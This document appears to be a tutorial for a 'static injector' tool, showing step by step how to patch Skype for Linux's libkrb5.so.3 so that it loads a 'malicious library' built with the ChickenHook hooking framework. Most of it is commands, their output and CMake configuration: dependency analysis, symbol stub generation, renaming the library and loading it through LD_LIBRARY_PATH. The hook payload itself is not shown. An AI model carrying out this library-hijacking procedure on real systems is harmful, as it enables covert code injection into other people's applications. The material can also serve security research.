# Introduction

# Example
### 1. Analyze the binary structure of our victim

To use static injector, we first have to analyze the target binary and it's dependency structure.
The idea is to inject chickenhook into one of it's dependencies. By doing this, we don't have to modify the binary itself.

To check the dependencies we use the ldd command:

```
ldd -v /usr/share/skypeforlinux/skypeforlinux
```
In the output we search for dependencies and sub dependencies so that we can inject between of them.
Output:

```
                linux-vdso.so.1 (0x00007ffdd63eb000)
        libnode.so => /usr/share/skypeforlinux/libnode.so (0x00007fdb5527b000)
        [...]
                libc.so.6 (GLIBC_2.3) => /lib/x86_64-linux-gnu/libc.so.6
        /usr/lib/x86_64-linux-gnu/libkrb5.so.3 :
                libresolv.so.2 (GLIBC_2.2.5) => /lib/x86_64-linux-gnu/libresolv.so.2
                libresolv.so.2 (GLIBC_2.9) => /lib/x86_64-linux-gnu/libresolv.so.2
                libk5crypto.so.3 (k5crypto_3_MIT) => /usr/lib/x86_64-linux-gnu/libk5crypto.so.3
                libkrb5support.so.0 (krb5support_0_MIT) => /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
                libkeyutils.so.1 (KEYUTILS_1.0) => /lib/x86_64-linux-gnu/libkeyutils.so.1
                libkeyutils.so.1 (KEYUTILS_1.5) => /lib/x86_64-linux-gnu/libkeyutils.so.1
                libkeyutils.so.1 (KEYUTILS_0.3) => /lib/x86_64-linux-gnu/libkeyutils.so.1
                libc.so.6 (GLIBC_2.14) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.8) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.16) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.4) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.3.4) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.2.5) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.3) => /lib/x86_64-linux-gnu/libc.so.6
        /usr/lib/x86_64-linux-gnu/libk5crypto.so.3:
                libkrb5support.so.0 (krb5support_0_MIT) => /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
                [...]

```

Let's have a look at libkrb5.so.3 and it's dependency libkrb5support.so.0 .

Our plan is to use Static injector to inject our library between those.

So the relationship before:

```
libkrb5.so.3 => libkrb5support.so.0
```

And here what we're going to reach:

```
libkrb5.so.3 => libaaaaaaaaaaaaa.so => libkrb5support.so.0
```

### 2. Retrieve information about the library we wan't to "replace"

```
readelf -a /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
```

In the output we can see that there are only about 90 symbol exported

```
   143: 0000000000005e70    57 FUNC    GLOBAL DEFAULT   13 k5_json_retain@@krb5support_0_MIT
   144: 0000000000003c00     5 FUNC    GLOBAL DEFAULT   13 krb5int_free_plugin_dir_d@@krb5support_0_MIT
   145: 00000000000065d0   116 FUNC    GLOBAL DEFAULT   13 k5_json_string_unbase64@@krb5support_0_MIT
```

We need to define this symbols in our binary because libkrb5.so.3 expects this symbols. If the dependency to replace has too much symbols you better search for an alternative.


### 3. Replace dependency and generate symbol cpp file
Now we're going to use static injector to change the dependencies and generate the cpp file. 
You can read how to build static injector in the README file.

#### 1. Create a working space in static injector:
```
cd linuxTest/
cp -R exampleAttack skypeAttack
cd ../build/linuxTest
make
cd skypeAttack
```
#### 2. Copy the target library (libkrb5.so.3) into your working space:

```
 cp /usr/lib/x86_64-linux-gnu/libkrb5.so.3 .
```

#### 3. Run static injector:

```
../staticInjector libkrb5.so.3 libkrb5support.so.0 /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
```

Output:
```
[...]
Adding: <krb5int_free_plugin_dir_data> type<b> st_value<3c00> st_info<12> st_other<7f083cf4a080>
Adding: <k5_json_string_unbase64> type<b> st_value<65d0> st_info<12> st_other<0>
Symbol hooks generation finished
```
This generated a file named:
```
libkrb5support.so.0.cpp
```
This file contains the symbols we have to export within our malicious library.

#### 4. Add symbols to your library

In CMakeLists.txt in linuxTest/skypeAttack you have to add the "libkrb5support.so.0.cpp" entry to add_library:

```
add_library (skypeAttack SHARED
        hook.cpp
        libkrb5support.so.0.cpp
        )
```

Also don't forget to rename the library from exampleAttack to skypeAttack

You're CMakeLists.txt should look like this:

```
cmake_minimum_required(VERSION 3.4.1)

add_library (skypeAttack SHARED
        hook.cpp
        libkrb5support.so.0.cpp
        )

target_include_directories(skypeAttack PUBLIC
        ${CMAKE_SOURCE_DIR}/artifacts/ChickenHook/${CMAKE_LIBRARY_ARCHITECTURE}/include/
        )
target_link_libraries(skypeAttack
        # add chickenhook here
        ${CMAKE_SOURCE_DIR}/artifacts/ChickenHook/${CMAKE_LIBRARY_ARCHITECTURE}/lib/libChickenHook.a
        dl
        pthread
        )

set_property(TARGET skypeAttack PROPERTY CXX_STANDARD 11)
set_property(TARGET skypeAttack PROPERTY POSITION_INDEPENDENT_CODE ON)
```

#### 5. build your library

change back to build/linuxTest/skypeAttack
and run again make

```
make
```

output:
```
[...]
[100%] Built target skypeAttack
```

#### 6. Change libskypeAttack.so name

Now we have to rename our malicious library to the name staticInjector generated for us. Let's have a look into libkrb5.so's dependency table:
```
ldd libkrb5.so.3
```

output:
```
        linux-vdso.so.1 (0x00007ffc0d9e4000)
        libk5crypto.so.3 => /usr/lib/x86_64-linux-gnu/libk5crypto.so.3 (0x00007f8916a6d000)
        libcom_err.so.2 => /lib/x86_64-linux-gnu/libcom_err.so.2 (0x00007f8916869000)
        libaaaaaaaaaaaaa.so => not found
        libkeyutils.so.1 => /lib/x86_64-linux-gnu/libkeyutils.so.1 (0x00007f8916665000)
        libresolv.so.2 => /lib/x86_64-linux-gnu/libresolv.so.2 (0x00007f891644a000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f8916059000)
        libkrb5support.so.0 => /usr/lib/x86_64-linux-gnu/libkrb5support.so.0 (0x00007f8915e4e000)
        libpthread.so.0 => /lib/x86_64-linux-gnu/libpthread.so.0 (0x00007f8915c2f000)
        /lib64/ld-linux-x86-64.so.2 (0x00007f8916f75000)
        libdl.so.2 => /lib/x86_64-linux-gnu/libdl.so.2 (0x00007f8915a2b000)

```

staticInjector generated the name "libaaaaaaaaaaaaa.so", so let's rename our library:

```
cp libskypeAttack.so libaaaaaaaaaaaaa.so
```

Now add your folder to LD_LIBRARY_PATH:

```
 export LD_LIBRARY_PATH=$LD_LIBRARY_PATH:$(pwd)
```

> Instead you can copy libaaaaaaaaaaaaa.so into /usr/lib/x86_64-linux-gnu/ but be careful! This can break your OS!

7. Start skype
Now run

```
/usr/share/skypeforlinux/skypeforlinux
```